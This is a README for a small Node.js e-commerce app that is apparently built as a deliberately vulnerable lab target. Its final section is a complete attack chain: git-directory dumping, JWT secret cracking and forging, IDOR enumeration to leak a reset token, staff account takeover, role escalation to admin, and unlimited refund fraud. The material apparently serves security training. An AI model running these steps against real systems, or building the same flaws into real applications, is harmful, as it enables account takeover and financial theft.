# Shop App

A small e-commerce web application built with Node.js, Express, PostgreSQL (Neon-hosted), and plain HTML/CSS/JS.

## Setup

1. Install dependencies:
   ```bash
   npm install
   ```

2. Create a `.env` file from `.env.example` and fill in your Neon PostgreSQL connection string and two separate JWT secrets:
   ```env
   DATABASE_URL=postgres://<user>:<password>@<neon-host>/<database>?sslmode=require
   USER_JWT_SECRET=<random-secret-for-customers>
   STAFF_JWT_SECRET=<different-random-secret-for-staff>
   PORT=3000
   ```

3. Apply the schema and seed sample data:
   ```bash
   npm run seed
   ```

4. Start the server:
   ```bash
   npm start
   ```

   Open `http://localhost:3000` in your browser.

## Seeded Accounts

| Role | Email | Password |
| --- | --- | --- |
| Demo customer | `<customer-email>` | `<customer-password>` |
| Support staff | `<support-email>` | `<support-password>` |
| Admin staff | `<admin-email>` | `<admin-password>` |
| Regular users | `<user1-email>`, `<user2-email>`, `<user3-email>`, `<user4-email>` | `<user-password>` |

## Pages

- Storefront: `/index.html`
- Product detail: `/product.html?id=<id>`
- Cart & checkout: `/cart.html`
- Customer orders & lookup by ID: `/orders.html`
- Customer login / register / password reset: `/login.html`, `/register.html`, `/reset-password.html`
- Staff login (direct URL only — not linked from main navigation): `/staff-login.html`
- Support dashboard: `/support.html`
- Admin dashboard: `/admin.html`

## ImageMagick Thumbnail Generation

`POST /admin/products/upload-image` calls ImageMagick's `convert` CLI to generate a `300x300` thumbnail. On Windows with ImageMagick 7, you can set `IMAGEMAGICK_BIN=magick` in `.env` if the legacy `convert` command is not on your `PATH`.

## Penetration Test — Attack Chain

Target: `<target-ip>:3000` (Kali attacker VM, host-only network)

```bash
# ===== 0. Connectivity =====
ping -c 2 <target-ip>
curl http://<target-ip>:3000/

# ===== 1. Recon =====
curl http://<target-ip>:3000/robots.txt
curl http://<target-ip>:3000/.git/HEAD
git-dumper http://<target-ip>:3000/.git/ ./dumped-src

# ===== 2. JWT Foothold =====
curl http://<target-ip>:3000/register -X POST -H "Content-Type: application/json" \
  -d '{"email":"<test-email>","password":"<test-password>"}'

curl http://<target-ip>:3000/login -X POST -H "Content-Type: application/json" \
  -d '{"email":"<test-email>","password":"<test-password>"}'
# -> copy the returned token as TOKEN

# crack signing secret offline
python3 jwt_tool.py <TOKEN> -C -d <path-to-wordlist>
# -> confirms secret: <recovered-secret>

# forge token with verified:true
python3 jwt_tool.py <TOKEN> -S hs256 -p "<recovered-secret>" -I -pc verified -pv true
# -> copy forged token as FORGED_TOKEN

# ===== 3. IDOR — find leaked reset token =====
for i in $(seq 1 10); do
  echo "order $i:"
  curl -s -H "Authorization: Bearer <FORGED_TOKEN>" http://<target-ip>:3000/order/$i
  echo
done
# -> leaked order reveals: reset_token=<leaked-token>, owner <support-email>

# ===== 4. Account Takeover =====
curl http://<target-ip>:3000/reset-password -X POST -H "Content-Type: application/json" \
  -d '{"token":"<leaked-token>","newPassword":"<new-password>"}'

curl http://<target-ip>:3000/staff-login -X POST -H "Content-Type: application/json" \
  -d '{"email":"<support-email>","password":"<new-password>"}'
# -> copy returned token as SUPPORT_TOKEN

# ===== 5. Privilege Escalation =====
curl http://<target-ip>:3000/support/update-profile -X POST \
  -H "Authorization: Bearer <SUPPORT_TOKEN>" -H "Content-Type: application/json" \
  -d '{"role":"admin"}'

curl http://<target-ip>:3000/staff-login -X POST -H "Content-Type: application/json" \
  -d '{"email":"<support-email>","password":"<new-password>"}'
# -> copy returned token as ADMIN_TOKEN (role now admin)

# ===== 6. Refund Abuse (Financial Fraud) =====
curl http://<target-ip>:3000/admin/refund -X POST \
  -H "Authorization: Bearer <ADMIN_TOKEN>" -H "Content-Type: application/json" \
  -d '{"amount":<refund-amount>,"accountId":<account-id>}'
# -> confirms refund issued with no re-auth, no cap, no log
```
